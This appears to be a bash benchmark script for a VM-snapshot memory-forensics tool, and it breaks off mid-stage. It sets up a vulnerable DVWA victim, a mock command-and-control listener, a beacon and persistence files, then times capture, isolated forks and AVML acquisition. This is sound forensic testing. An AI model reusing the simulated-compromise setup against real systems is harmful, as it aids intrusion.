#!/usr/bin/env bash
# Virtax Twin evidence-program bench (runs on the boxd twin-a host).
#
#   MODE=all ./scripts/bench-evidence.sh                 # setup + N capture/fork + N acquire/analyze + failure + summary
#   MODE=setup ./scripts/bench-evidence.sh               # create case, victim, mock C2, steal probe
#   MODE=capture-fork CF_N=100 CF_START=1 ./scripts/bench-evidence.sh
#   MODE=acquire-analyze AA_N=20 AA_START=1 ./scripts/bench-evidence.sh
#   MODE=failure ./scripts/bench-evidence.sh             # kill -9 fork VMM mid-AVML + kill -9 a machine mid-capture
#   MODE=summarize ./scripts/bench-evidence.sh           # results/boxd/summary.md from the CSVs
#   MODE=cleanup ./scripts/bench-evidence.sh             # remove the case's vx machines/points/disks/networks
#
# Emits rows with the exact columns in docs/evidence-program.md (plus trial_id) into
# results/boxd/{capture_fork,acquisition,analysis}.csv via scripts/bench_emit.py, keeps
# raw stage JSON/err logs under evidence/evidence-program/<run>/ (gitignored), and writes
# results/boxd/failure_injection.log and results/boxd/summary.md.
set -euo pipefail

REPO="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$REPO"
export PATH="$HOME/.cargo/bin:$HOME/bin:$PATH"
export VIRTAX_API="${VIRTAX_API:-10.45.223.14}"
if [ -z "${VIRTAX_API_KEY:-}" ]; then
  VIRTAX_API_KEY="$(cat "$HOME/.virtax-api-key")"
  export VIRTAX_API_KEY
fi
VX="${VX:-$HOME/bin/vx}"
AVML="${AVML:-$HOME/bin/avml}"
VOL_PYTHON="${VOL_PYTHON:-$HOME/vol/bin/python}"
VOL5="${VOL5:-$HOME/evidence/vol5.py}"
VOL_BIN="${VOL_BIN:-$HOME/vol/bin/vol}"
ISF_OCI="${ISF_OCI:-$HOME/evidence/isf}"
TWIN="$REPO/target/release/twin"
MODE="${MODE:-all}"
CF_N="${CF_N:-100}"
CF_START="${CF_START:-1}"
AA_N="${AA_N:-20}"
AA_START="${AA_START:-1}"
STEAL_SECONDS="${STEAL_SECONDS:-60}"
HOST_DESC="${HOST_DESC:-$(hostname) (boxd 16 vCPU / 32 GiB, fra)}"
VICTIM_IMAGE="vulnerables/web-dvwa@sha256:dae203fe11646a86937bf04db0079adef295f426da68a92b40e3b181f337daa7"

log() { printf '[%s] %s\n' "$(date -u +%FT%TZ)" "$*"; }
die() { log "FAIL: $*"; exit 1; }

pool_line() {
  "$VX" cluster pool 2>/dev/null | awk '$1=="local"{ $1=""; sub(/^ /,""); print }' | tr '\n' ' ' | sed 's/  */ /g; s/ $//'
}
mem_avail_mib() { awk '/^MemAvailable/{print int($2/1024)}' /proc/meminfo; }
mem_used_mib() { awk '/^MemTotal/{t=$2} /^MemAvailable/{a=$2} END{print int((t-a)/1024)}' /proc/meminfo; }
clean_victim_markers() {
  "$VX" machine exec "$VICTIM_MACHINE" -- bash -c 'for p in $(pgrep -f "^TWINPROV_" 2>/dev/null); do kill -9 "$p" 2>/dev/null || true; done; rm -f /dev/shm/twin-provenance-* 2>/dev/null || true; echo CLEAN_OK' >/dev/null 2>&1 || true
}

# Resolve the virtax-vmm process backing a running machine from the worker journal:
# each machine consumes the most recent "a spare vmm is started socket=..." spare
# started before its "the machine runs id=<id>" line. Echoes "<pid> <socket>".
find_vmm_for_machine() {
  local mid="$1"
  local lines run_ts sock pid
  lines=$(journalctl -u virtax-worker --since "@$(( $(date +%s) - 900 ))" --no-pager -o short-unix 2>/dev/null | grep -E "a spare vmm is started|the machine runs id=$mid" || true)
  run_ts=$(echo "$lines" | grep "the machine runs id=$mid" | tail -1 | awk '{print $1}')
  [ -n "$run_ts" ] || return 1
  sock=$(echo "$lines" | grep "a spare vmm is started" | awk -v t="$run_ts" '$1 <= t' | tail -1 | grep -o 'vmm\.[0-9a-f]*\.sock' || true)
  [ -n "$sock" ] || return 1
  pid=$(ps -eo pid,args | grep virtax-vmm | grep -v grep | grep -- "--orders /run/virtax/vmm/$sock" | awk '{print $1}' | head -1 || true)
  [ -n "$pid" ] || return 1
  echo "$pid $sock"
}

load_env() {
  if [ -n "${EP_RAW:-}" ]; then
    RAW="$EP_RAW"
  else
    RAW="$(ls -1dt "$REPO"/evidence/evidence-program/*/ 2>/dev/null | head -1 || true)"
    RAW="${RAW%/}"
  fi
  [ -n "$RAW" ] && [ -f "$RAW/env.sh" ] || die "no evidence-program env.sh found (run MODE=setup first or set EP_RAW)"
  # shellcheck disable=SC1091
  . "$RAW/env.sh"
  STATE="$CASE/state.json"
  LEDGER="$CASE/ledger.jsonl"
  KEY="$CASE/case.key"
  PUB="$CASE/case.pub"
  [ -x "$TWIN" ] || die "twin binary missing at $TWIN"
}

write_env() {
  {
    printf 'RUN=%q\n' "$RUN"
    printf 'CASE=%q\n' "$CASE"
    printf 'RAW=%q\n' "$RAW"
    printf 'VICTIM_MACHINE=%q\n' "$VICTIM_MACHINE"
    printf 'VICTIM_IP=%q\n' "$VICTIM_IP"
    printf 'VICTIM_NET=%q\n' "$VICTIM_NET"
    printf 'C2_MACHINE=%q\n' "$C2_MACHINE"
    printf 'C2_IP=%q\n' "$C2_IP"
    printf 'OPEN_NET=%q\n' "$OPEN_NET"
    printf 'STEAL_PCT=%q\n' "$STEAL_PCT"
    printf 'VICTIM_LA57_LINES=%q\n' "$VICTIM_LA57_LINES"
    printf 'HOST_DESC=%q\n' "$HOST_DESC"
    printf 'VICTIM_IMAGE=%q\n' "$VICTIM_IMAGE"
  } > "$RAW/env.sh"
}

run_capture() { # name out_json err_file -> CAP_RC, CAP_WALL_MS
  local name="$1" out="$2" err="$3"
  local t0
  t0=$(date +%s%N)
  set +e
  "$TWIN" capture --machine "$VICTIM_MACHINE" --name "$name" --ledger "$LEDGER" --key "$KEY" --actor twin-cli \
    --state "$STATE" --vx "$VX" --json > "$out" 2> "$err"
  CAP_RC=$?
  set -e
  CAP_WALL_MS=$(( ($(date +%s%N) - t0) / 1000000 ))
}

run_fork() { # point name network out_json err_file -> FORK_RC
  local point="$1" name="$2" network="$3" out="$4" err="$5"
  set +e
  "$TWIN" fork --point "$point" --name "$name" --network "$network" --egress eth0=none \
    --probe-port 80 --probe-path /login.php \
    --ledger "$LEDGER" --key "$KEY" --actor twin-cli --state "$STATE" --vx "$VX" --json > "$out" 2> "$err"
  FORK_RC=$?
  set -e
}

run_point_proof() { # point network out_json err_file -> PROOF_RC
  local point="$1" network="$2" out="$3" err="$4"
  set +e
  "$TWIN" point-proof --point "$point" --network "$network" --case "$CASE" \
    --ledger "$LEDGER" --key "$KEY" --actor twin-cli --state "$STATE" --vx "$VX" --json > "$out" 2> "$err"
  PROOF_RC=$?
  set -e
}

cleanup_vx() { # fork_id point_id net_id out_dir
  local fork="${1:-}" point="${2:-}" net="${3:-}" outdir="${4:-}"
  local k
  if [ -n "$fork" ]; then
    for k in 1 2 3; do
      timeout 30 "$VX" machine stop --force --wait "$fork" >/dev/null 2>&1 || true
      timeout 30 "$VX" machine remove --disks all "$fork" >/dev/null 2>&1 || true
      if ! "$VX" machine get "$fork" >/dev/null 2>&1; then break; fi
      sleep 1
    done
  fi
  if [ -n "$point" ]; then
    for k in 1 2 3; do
      "$VX" point remove "$point" >/dev/null 2>&1 || true
      if ! "$VX" point get "$point" >/dev/null 2>&1; then break; fi
      sleep 1
    done
  fi
  if [ -n "$net" ]; then
    for k in 1 2 3; do
      "$VX" network remove "$net" >/dev/null 2>&1 || true
      if ! "$VX" network list --json 2>/dev/null | jq -e --arg id "$net" '.networks[] | select(.id==$id)' >/dev/null 2>&1; then break; fi
      sleep 1
    done
  fi
  [ -n "$outdir" ] && rm -rf "$outdir" || true
}

append_rows() { # jsonl target schema
  python3 "$REPO/scripts/bench_emit.py" append --jsonl "$1" --target "$2" --schema "$3" >> "$RAW/emit.log" 2>&1 || log "WARN: append failed for $2 (see $RAW/emit.log)"
}

# ---------------------------------------------------------------------------
# setup
# ---------------------------------------------------------------------------
mode_setup() {
  RUN="${RUN:-$(date -u +%m%d%H%M%S)}"
  CASE="${CASE_DIR:-$HOME/twin-cases/ep-$RUN}"
  RAW="$REPO/evidence/evidence-program/$RUN"
  mkdir -p "$CASE"/{out,logs} "$RAW"/{cf,aa,failure}
  STATE="$CASE/state.json"; LEDGER="$CASE/ledger.jsonl"; KEY="$CASE/case.key"; PUB="$CASE/case.pub"

  log "setup case=$CASE raw=$RAW run=$RUN host=$HOST_DESC"
  if [ ! -x "$TWIN" ]; then
    log "building twin (release)"
    cargo build --release --quiet
  fi
  [ -x "$TWIN" ] || die "twin binary missing after build"
  [ -x "$AVML" ] || die "avml not found at $AVML"
  [ -f "$VOL5" ] || die "vol5.py not found at $VOL5"
  [ -d "$ISF_OCI" ] || die "OCI ISF dir not found at $ISF_OCI"
  if [ ! -x "$REPO/bin/beacon" ]; then
    log "building benign beacon (static linux/amd64 via docker)"
    docker build -q -t twin-beacon:p0 scenario/beacon >/dev/null
    CID=$(docker create twin-beacon:p0)
    mkdir -p "$REPO/bin"
    docker cp "$CID:/beacon" "$REPO/bin/.beacon.$$" >/dev/null
    docker rm "$CID" >/dev/null
    mv -f "$REPO/bin/.beacon.$$" "$REPO/bin/beacon"
    chmod 755 "$REPO/bin/beacon"
  fi
  BEACON_SHA="$(sha256sum "$REPO/bin/beacon" | cut -d' ' -f1)"

  {
    echo "uname: $(uname -a)"
    echo "cpu: $(grep -m1 'model name' /proc/cpuinfo || true)"
    echo "vx version: $("$VX" version 2>&1 | head -2 | tr '\n' ' ')"
    echo "vx cluster version: $("$VX" cluster version 2>&1 | head -3 | tr '\n' ' ')"
    echo "vx node list:"; "$VX" node list 2>&1 || true
    echo "vx cluster pool:"; "$VX" cluster pool 2>&1 || true
    echo "df -h /: $(df -h / | tail -1)"
    echo "free -m: $(free -m | awk '/^Mem:/{print "total="$2" used="$3" avail="$7}')"
    echo "beacon sha256: $BEACON_SHA"
    echo "twin version: $("$TWIN" --version 2>&1 | head -1)"
    echo "yara: $(yara --version 2>&1 | head -1)"
    echo "avml sha256: $(sha256sum "$AVML" | cut -d' ' -f1)"
    echo "vol5.py: $(sha256sum "$VOL5" | cut -d' ' -f1)"
  } > "$RAW/environment.txt"

  if [ "${STEAL_SECONDS:-60}" -gt 0 ]; then
    log "${STEAL_SECONDS} s CPU steal probe"
    read_cpu() { awk '/^cpu /{print $2,$3,$4,$5,$6,$7,$8,$9}' /proc/stat; }
    B=$(read_cpu); T0=$(date +%s.%N)
    taskset -c 0 sh -c "end=\$(( \$(date +%s) + ${STEAL_SECONDS} )); while [ \$(date +%s) -lt \$end ]; do :; done"
    T1=$(date +%s.%N); A=$(read_cpu)
    python3 - "$B" "$A" "$T0" "$T1" > "$CASE/logs/steal.log" <<'PY'
import sys
b=list(map(int,sys.argv[1].split())); a=list(map(int,sys.argv[2].split()))
names=['user','nice','system','idle','iowait','irq','softirq','steal']
d=[a[i]-b[i] for i in range(8)]; tot=sum(d)
print("wall_s=%.2f total_ticks=%d"%(float(sys.argv[4])-float(sys.argv[3]),tot))
for n,v in zip(names,d):
    print("  %-8s %8d  %6.2f%%"%(n,v,100.0*v/tot if tot else 0))
PY
    cp "$CASE/logs/steal.log" "$RAW/steal.log"
    STEAL_PCT=$(awk '/steal/{gsub("%","",$3); print $3}' "$CASE/logs/steal.log" | tail -1)
  else
    STEAL_PCT="0.00"
    echo "steal probe skipped" > "$RAW/steal.log"
  fi
  log "steal=${STEAL_PCT}%"

  "$TWIN" keygen --out "$CASE/case" > "$RAW/logs-keygen.log"
  "$TWIN" ledger init --ledger "$LEDGER" --case "ep-$RUN" --key "$KEY" --actor twin-cli \
    --payload "{\"scenario\":\"twin-controlled-v1\",\"label\":\"evidence program - controlled benign scenario\",\"cluster_version\":\"0.1.26\",\"host\":\"$(hostname)\",\"run\":\"$RUN\"}" \
    > "$RAW/ledger-init.log"

  VICTIM_NET=$("$VX" network create --name "ep-victim-$RUN" --json | jq -r .id)
  OPEN_NET=$("$VX" network create --name "ep-open-$RUN" --json | jq -r .id)
  log "networks: victim=$VICTIM_NET open=$OPEN_NET"

  C2_DISK=$("$VX" disk from-image python:3.12-slim --name "ep-c2-img-$RUN" --json | jq -r .id)
  "$VX" disk wait "$C2_DISK" >/dev/null
  C2_MACHINE=$("$VX" machine create "$C2_DISK" --name "ep-c2-$RUN" --cpus 1 --memory 512M \
    --net "eth0=$OPEN_NET" --egress eth0=none --wait --json -- python3 -c "import time; time.sleep(1000000)" | jq -r .id)
  C2_IP=$("$VX" machine get "$C2_MACHINE" --json | jq -r '.shape.devices[] | select(.kind=="net" and .name=="eth0") | .address')
  "$VX" machine fs write "$C2_MACHINE" /tmp/mock_c2.py --input scenario/mock_c2/mock_c2.py --mode 644 >/dev/null
  "$VX" machine exec "$C2_MACHINE" -- bash -c 'nohup python3 /tmp/mock_c2.py --host 0.0.0.0 --port 4444 --log /tmp/mock_c2.jsonl >/tmp/mock_c2.out 2>&1 & sleep 0.5; python3 -c "import socket; s=socket.create_connection((\"127.0.0.1\",4444),2); s.sendall(b\"PING\n\"); print(s.recv(64))"' \
    > "$RAW/mock-c2-start.log" 2>&1
  log "mock C2: $C2_MACHINE ip=$C2_IP:4444"

  VICTIM_DISK=$("$VX" disk from-image "$VICTIM_IMAGE" --name "ep-victim-img-$RUN" --json | jq -r .id)
  "$VX" disk wait "$VICTIM_DISK" >/dev/null
  VICTIM_MACHINE=$("$VX" machine create "$VICTIM_DISK" --name "ep-victim-$RUN" --cpus 2 --memory 2G \
    --net "eth0=$VICTIM_NET" --egress eth0=all --wait --json | jq -r .id)
  VICTIM_IP=$("$VX" machine get "$VICTIM_MACHINE" --json | jq -r '.shape.devices[] | select(.kind=="net" and .name=="eth0") | .address')
  log "victim: $VICTIM_MACHINE ip=$VICTIM_IP"

  for pair in "p0_wait_http.sh:$REPO/scenario/harness/p0_wait_http.sh:755" "p0_victim_boot_fix.sh:$REPO/scenario/harness/p0_victim_boot_fix.sh:755" "beacon:$REPO/bin/beacon:755" "persistence.sh:$REPO/scenario/persistence/persistence.sh:755" "twin-beacon.cron:$REPO/scenario/persistence/twin-beacon.cron:644" "p0_victim_setup.sh:$REPO/scenario/harness/p0_victim_setup.sh:755" "p0_victim_state.sh:$REPO/scenario/harness/p0_victim_state.sh:755"; do
    name="${pair%%:*}"; rest="${pair#*:}"; path="${rest%:*}"; mode="${rest##*:}"
    "$VX" machine fs write "$VICTIM_MACHINE" "/tmp/$name" --input "$path" --mode "$mode" >/dev/null
  done
  "$VX" machine exec "$VICTIM_MACHINE" -- bash /tmp/p0_victim_boot_fix.sh > "$RAW/logs-victim-boot-fix.log" 2>&1
  "$VX" machine exec "$VICTIM_MACHINE" -- bash /tmp/p0_wait_http.sh > "$RAW/logs-victim-app-wait.log" 2>&1
  "$VX" machine exec "$VICTIM_MACHINE" --env "C2_HOST=$C2_IP" --env "C2_PORT=4444" -- bash /tmp/p0_victim_setup.sh > "$RAW/logs-victim-setup.log" 2>&1
  sleep 2
  "$VX" machine exec "$VICTIM_MACHINE" -- bash /tmp/p0_victim_state.sh > "$RAW/victim-state-setup.txt" 2>&1 || true
  VICTIM_LA57_LINES=$("$VX" machine exec "$VICTIM_MACHINE" -- bash -c 'grep -c la57 /proc/cpuinfo || true' 2>/dev/null | tr -d '[:space:]' || echo 0)
  VICTIM_LA57_LINES="${VICTIM_LA57_LINES:-0}"
  log "victim la57 lines=$VICTIM_LA57_LINES"

  write_env
  log "setup complete: $RAW/env.sh"
}

# ---------------------------------------------------------------------------
# capture / fork trials (E1)
# ---------------------------------------------------------------------------
mode_capture_fork() {
  load_env
  mkdir -p "$RAW/cf"
  local rows="$RAW/cf/rows.jsonl"
  local i trial_id t0 t1
  for i in $(seq "$CF_START" "$CF_N"); do
    trial_id=$(printf "ep-cf-%03d" "$i")
    t0=$(date +%s%N)
    log "cf $i/$CF_N ($trial_id) start"
    clean_victim_markers
    local pool_before mem_before pool_after mem_after pool_fork mem_fork
    pool_before=$(pool_line); mem_before=$(mem_avail_mib)
    run_capture "$trial_id" "$RAW/cf/capture-$i.json" "$RAW/cf/capture-$i.err"
    if [ "$CAP_RC" != "0" ]; then
      local err
      err=$(head -c 300 "$RAW/cf/capture-$i.err" | tr '\n' ' ' | tr ';' ',')
      jq -cn --arg trial_id "$trial_id" --arg trial "$i" --arg run_kind "capture" \
        --arg machine "$VICTIM_MACHINE" --arg point_id "" --arg fork_id "" \
        --arg capture_pause_ms "" --arg point_ready_ms "" --arg fork_start_ms "" \
        --arg host "$HOST_DESC" --arg cpu_steal_pct "$STEAL_PCT" \
        --arg notes "status=fail rc=$CAP_RC err=$err; pool_before=$pool_before; mem_avail_mib=$mem_before" \
        '{trial_id:$trial_id,trial:$trial,run_kind:$run_kind,machine:$machine,point_id:$point_id,fork_id:$fork_id,capture_pause_ms:$capture_pause_ms,point_ready_ms:$point_ready_ms,fork_start_ms:$fork_start_ms,host:$host,cpu_steal_pct:$cpu_steal_pct,notes:$notes}' >> "$rows"
      append_rows "$rows" "results/boxd/capture_fork.csv" "capture_fork"
      log "cf $i capture FAIL rc=$CAP_RC err=$err"
      continue
    fi
    local point_id cap_ms ready_ms pin_ms marker_pid marker_rb held_chk held_mach held_coll held_unsure
    point_id=$(jq -r .point_id "$RAW/cf/capture-$i.json")
    cap_ms=$(jq -r .capture_pause_ms "$RAW/cf/capture-$i.json")
    ready_ms=$(jq -r .point_ready_ms "$RAW/cf/capture-$i.json")
    pin_ms=$(jq -r .pinned_wait_ms "$RAW/cf/capture-$i.json")
    marker_pid=$(jq -r .marker_pid "$RAW/cf/capture-$i.json")
    marker_rb=$(jq -r .marker_readback_ok "$RAW/cf/capture-$i.json")
    held_chk=$(jq -r '.guard.held_guard.checked' "$RAW/cf/capture-$i.json")
    held_mach=$(jq -r '.guard.held_guard.machines' "$RAW/cf/capture-$i.json")
    held_coll=$(jq -r '.guard.held_guard.region_collisions' "$RAW/cf/capture-$i.json")
    held_unsure=$(jq -r '.guard.held_guard.target_unsure' "$RAW/cf/capture-$i.json")
    pool_after=$(pool_line); mem_after=$(mem_avail_mib)
    local la57_flag
    if [ "${VICTIM_LA57_LINES:-0}" -gt 0 ]; then la57_flag=true; else la57_flag=false; fi
    jq -cn --arg trial_id "$trial_id" --arg trial "$i" --arg run_kind "capture" \
      --arg machine "$VICTIM_MACHINE" --arg point_id "$point_id" --arg fork_id "" \
      --arg capture_pause_ms "$cap_ms" --arg point_ready_ms "$ready_ms" --arg fork_start_ms "" \
      --arg host "$HOST_DESC" --arg cpu_steal_pct "$STEAL_PCT" \
      --arg notes "status=ok; wall_ms=$CAP_WALL_MS; pinned_wait_ms=$pin_ms; marker_pid=$marker_pid; marker_readback=$marker_rb; guest_la57=$la57_flag (lines=${VICTIM_LA57_LINES:-0}); held_guard=checked:$held_chk,machines:$held_mach,collisions:$held_coll,unsure:$held_unsure; pool_before=$pool_before; pool_after=$pool_after; mem_avail_mib=$mem_after" \
      '{trial_id:$trial_id,trial:$trial,run_kind:$run_kind,machine:$machine,point_id:$point_id,fork_id:$fork_id,capture_pause_ms:$capture_pause_ms,point_ready_ms:$point_ready_ms,fork_start_ms:$fork_start_ms,host:$host,cpu_steal_pct:$cpu_steal_pct,notes:$notes}' >> "$rows"

    local proof_net="ep-proof-$RUN-cf$i"
    run_point_proof "$point_id" "$proof_net" "$RAW/cf/proof-$i.json" "$RAW/cf/proof-$i.err"
    if [ "$PROOF_RC" != "0" ]; then
      local perr proof_net_id
      perr=$(head -c 300 "$RAW/cf/proof-$i.err" | tr '\n' ' ' | tr ';' ',')
      proof_net_id=$("$VX" network list --json 2>/dev/null | jq -r --arg n "$proof_net" '.networks[] | select(.name==$n) | .id' | head -1 || true)
      jq -cn --arg trial_id "$trial_id" --arg trial "$i" --arg run_kind "fork" \
        --arg machine "" --arg point_id "$point_id" --arg fork_id "" \
        --arg capture_pause_ms "" --arg point_ready_ms "" --arg fork_start_ms "" \
        --arg host "$HOST_DESC" --arg cpu_steal_pct "$STEAL_PCT" \
        --arg notes "status=fail stage=point-proof rc=$PROOF_RC err=$perr; point_id=$point_id; network=$proof_net" \
        '{trial_id:$trial_id,trial:$trial,run_kind:$run_kind,machine:$machine,point_id:$point_id,fork_id:$fork_id,capture_pause_ms:$capture_pause_ms,point_ready_ms:$point_ready_ms,fork_start_ms:$fork_start_ms,host:$host,cpu_steal_pct:$cpu_steal_pct,notes:$notes}' >> "$rows"
      cleanup_vx "" "$point_id" "$proof_net_id" ""
      append_rows "$rows" "results/boxd/capture_fork.csv" "capture_fork"
      log "cf $i point-proof FAIL rc=$PROOF_RC err=$perr"
      continue
    fi

    local fork_name="cf-fork-$i" net_name="ep-iso-$RUN-cf$i"
    run_fork "$point_id" "$fork_name" "$net_name" "$RAW/cf/fork-$i.json" "$RAW/cf/fork-$i.err"
    local fork_id="" net_id=""
    if [ "$FORK_RC" != "0" ]; then
      net_id=$("$VX" network list --json 2>/dev/null | jq -r --arg n "$net_name" '.networks[] | select(.name==$n) | .id' | head -1 || true)
      local ferr
      ferr=$(head -c 300 "$RAW/cf/fork-$i.err" | tr '\n' ' ' | tr ';' ',')
      jq -cn --arg trial_id "$trial_id" --arg trial "$i" --arg run_kind "fork" \
        --arg machine "" --arg point_id "$point_id" --arg fork_id "" \
        --arg capture_pause_ms "" --arg point_ready_ms "" --arg fork_start_ms "" \
        --arg host "$HOST_DESC" --arg cpu_steal_pct "$STEAL_PCT" \
        --arg notes "status=fail rc=$FORK_RC err=$ferr; point_id=$point_id; network=$net_name" \
        '{trial_id:$trial_id,trial:$trial,run_kind:$run_kind,machine:$machine,point_id:$point_id,fork_id:$fork_id,capture_pause_ms:$capture_pause_ms,point_ready_ms:$point_ready_ms,fork_start_ms:$fork_start_ms,host:$host,cpu_steal_pct:$cpu_steal_pct,notes:$notes}' >> "$rows"
      cleanup_vx "" "$point_id" "$net_id" ""
      append_rows "$rows" "results/boxd/capture_fork.csv" "capture_fork"
      log "cf $i fork FAIL rc=$FORK_RC err=$ferr"
      continue
    fi
    fork_id=$(jq -r .twin_id "$RAW/cf/fork-$i.json")
    net_id=$(jq -r .network_id "$RAW/cf/fork-$i.json")
    local start_ms disk_ms addr dns tcp80 tcp443 local_svc iso_status
    start_ms=$(jq -r .start_latency_ms "$RAW/cf/fork-$i.json")
    disk_ms=$(jq -r .disk_copy_ms "$RAW/cf/fork-$i.json")
    addr=$(jq -r .address "$RAW/cf/fork-$i.json")
    dns=$(jq -r '.isolation_checks.dns_example_com // ""' "$RAW/cf/fork-$i.json")
    tcp80=$(jq -r '.isolation_checks["tcp_1.1.1.1:80"] // ""' "$RAW/cf/fork-$i.json")
    tcp443=$(jq -r '.isolation_checks["tcp_1.1.1.1:443"] // ""' "$RAW/cf/fork-$i.json")
    local_svc=$(jq -r '.isolation_checks.local_service // ""' "$RAW/cf/fork-$i.json")
    local fork_la57
    fork_la57=$("$VX" machine exec "$fork_id" -- bash -c 'grep -c la57 /proc/cpuinfo || true' 2>/dev/null | tr -d '[:space:]' || echo 0)
    local la57_fork_flag
    if [ "${fork_la57:-0}" -gt 0 ]; then la57_fork_flag=true; else la57_fork_flag=false; fi
    pool_fork=$(pool_line); mem_fork=$(mem_avail_mib)
    case "$local_svc" in
      OK*) iso_status="ok" ;;
      *) iso_status="fail" ;;
    esac
    jq -cn --arg trial_id "$trial_id" --arg trial "$i" --arg run_kind "fork" \
      --arg machine "$fork_id" --arg point_id "$point_id" --arg fork_id "$fork_id" \
      --arg capture_pause_ms "" --arg point_ready_ms "" --arg fork_start_ms "$start_ms" \
      --arg host "$HOST_DESC" --arg cpu_steal_pct "$STEAL_PCT" \
      --arg notes "status=$iso_status; disk_copy_ms=$disk_ms; address=$addr; network=$net_name; egress=eth0=none; guest_la57=$la57_fork_flag (lines=${fork_la57:-0}); dns=$dns; tcp_1.1.1.1:80=$tcp80; tcp_1.1.1.1:443=$tcp443; local_service=$local_svc; pool_after_fork=$pool_fork; mem_avail_mib=$mem_fork" \
      '{trial_id:$trial_id,trial:$trial,run_kind:$run_kind,machine:$machine,point_id:$point_id,fork_id:$fork_id,capture_pause_ms:$capture_pause_ms,point_ready_ms:$point_ready_ms,fork_start_ms:$fork_start_ms,host:$host,cpu_steal_pct:$cpu_steal_pct,notes:$notes}' >> "$rows"
    cleanup_vx "$fork_id" "$point_id" "$net_id" ""
    append_rows "$rows" "results/boxd/capture_fork.csv" "capture_fork"
    t1=$(date +%s%N)
    log "cf $i/$CF_N done: pause=${cap_ms}ms ready=${ready_ms}ms pin=${pin_ms}ms fork=${start_ms}ms status=$iso_status wall=$(( (t1 - t0) / 1000000 ))ms"
  done
  append_rows "$rows" "results/boxd/capture_fork.csv" "capture_fork"
  log "capture-fork mode complete (CF_START=$CF_START CF_N=$CF_N)"
}

# ---------------------------------------------------------------------------
# acquisition + analysis runs (E2/E3)
# ---------------------------------------------------------------------------
mode_acquire_analyze() {
  load_env
  mkdir -p "$RAW/aa"
  local acq_rows="$RAW/aa/acquisition.jsonl" ana_rows="$RAW/aa/analysis.jsonl"
  local i trial_id t0 t1
  for i in $(seq "$AA_START" "$AA_N"); do
    trial_id=$(printf "ep-aa-%03d" "$i")
    t0=$(date +%s%N)
    log "aa $i/$AA_N ($trial_id) start"
    clean_victim_markers
    run_capture "$trial_id" "$RAW/aa/capture-$i.json" "$RAW/aa/capture-$i.err"
    if [ "$CAP_RC" != "0" ]; then
      local err
      err=$(head -c 300 "$RAW/aa/capture-$i.err" | tr '\n' ' ' | tr ';' ',')
      jq -cn --arg trial_id "$trial_id" --arg fork_id "" --arg tool "avml" \
        --arg notes "status=fail stage=capture rc=$CAP_RC err=$err" \
        '{trial_id:$trial_id,run:"",trial_at:"",fork_id:$fork_id,tool:$tool,tool_version:"",tool_sha256:"",dump_size_bytes:"",sha256_in_fork:"",sha256_out_of_fork:"",hash_match:"false",proc_version:"",la57_flag:"",provenance_marker_ok:"false",started_at:"",ended_at:"",wall_ms:"",notes:$notes}' >> "$acq_rows"
      append_rows "$acq_rows" "results/boxd/acquisition.csv" "acquisition"
      log "aa $i capture FAIL rc=$CAP_RC err=$err"
      continue
    fi
    local point_id cap_ms ready_ms pin_ms marker_pid
    point_id=$(jq -r .point_id "$RAW/aa/capture-$i.json")
    cap_ms=$(jq -r .capture_pause_ms "$RAW/aa/capture-$i.json")
    ready_ms=$(jq -r .point_ready_ms "$RAW/aa/capture-$i.json")
    pin_ms=$(jq -r .pinned_wait_ms "$RAW/aa/capture-$i.json")
    marker_pid=$(jq -r .marker_pid "$RAW/aa/capture-$i.json")
    local proof_net="ep-proof-$RUN-aa$i"
    run_point_proof "$point_id" "$proof_net" "$RAW/aa/proof-$i.json" "$RAW/aa/proof-$i.err"
    if [ "$PROOF_RC" != "0" ]; then
      local perr proof_net_id
      perr=$(head -c 300 "$RAW/aa/proof-$i.err" | tr '\n' ' ' | tr ';' ',')
      proof_net_id=$("$VX" network list --json 2>/dev/null | jq -r --arg n "$proof_net" '.networks[] | select(.name==$n) | .id' | head -1 || true)
      jq -cn --arg trial_id "$trial_id" --arg fork_id "" --arg tool "avml" \
        --arg notes "status=fail stage=point-proof rc=$PROOF_RC err=$perr; point_id=$point_id; capture_pause_ms=$cap_ms; point_ready_ms=$ready_ms" \
        '{trial_id:$trial_id,run:"",trial_at:"",fork_id:$fork_id,tool:$tool,tool_version:"",tool_sha256:"",dump_size_bytes:"",sha256_in_fork:"",sha256_out_of_fork:"",hash_match:"false",proc_version:"",la57_flag:"",provenance_marker_ok:"false",started_at:"",ended_at:"",wall_ms:"",notes:$notes}' >> "$acq_rows"
      cleanup_vx "" "$point_id" "$proof_net_id" ""
      append_rows "$acq_rows" "results/boxd/acquisition.csv" "acquisition"
      log "aa $i point-proof FAIL rc=$PROOF_RC err=$perr"
      continue
    fi

    local fork_name="aa-fork-$i" net_name="ep-iso-$RUN-aa$i"
    run_fork "$point_id" "$fork_name" "$net_name" "$RAW/aa/fork-$i.json" "$RAW/aa/fork-$i.err"
    if [ "$FORK_RC" != "0" ]; then
      local ferr net_id
      ferr=$(head -c 300 "$RAW/aa/fork-$i.err" | tr '\n' ' ' | tr ';' ',')
      net_id=$("$VX" network list --json 2>/dev/null | jq -r --arg n "$net_name" '.networks[] | select(.name==$n) | .id' | head -1 || true)
      jq -cn --arg trial_id "$trial_id" --arg fork_id "" --arg tool "avml" \
        --arg notes "status=fail stage=fork rc=$FORK_RC err=$ferr; point_id=$point_id; capture_pause_ms=$cap_ms; point_ready_ms=$ready_ms" \
        '{trial_id:$trial_id,run:"",trial_at:"",fork_id:$fork_id,tool:$tool,tool_version:"",tool_sha256:"",dump_size_bytes:"",sha256_in_fork:"",sha256_out_of_fork:"",hash_match:"false",proc_version:"",la57_flag:"",provenance_marker_ok:"false",started_at:"",ended_at:"",wall_ms:"",notes:$notes}' >> "$acq_rows"
      cleanup_vx "" "$point_id" "$net_id" ""
      append_rows "$acq_rows" "results/boxd/acquisition.csv" "acquisition"
      log "aa $i fork FAIL rc=$FORK_RC err=$ferr"
      continue
    fi
    local fork_id net_id start_ms disk_ms
    fork_id=$(jq -r .twin_id "$RAW/aa/fork-$i.json")
    net_id=$(jq -r .network_id "$RAW/aa/fork-$i.json")
    start_ms=$(jq -r .start_latency_ms "$RAW/aa/fork-$i.json")
    disk_ms=$(jq -r .disk_copy_ms "$RAW/aa/fork-$i.json")

    local out_dir="$CASE/aa/$i/out"
    mkdir -p "$CASE/aa/$i"
    set +e
    "$TWIN" acquire --fork "$fork_id" --tool avml --out "$out_dir" --avml "$AVML" \
      --state "$STATE" --ledger "$LEDGER" --key "$KEY" --actor twin-cli --vx "$VX" --json \
      > "$RAW/aa/acquire-$i.json" 2> "$RAW/aa/acquire-$i.err"
    ACQ_RC=$?
    set -e
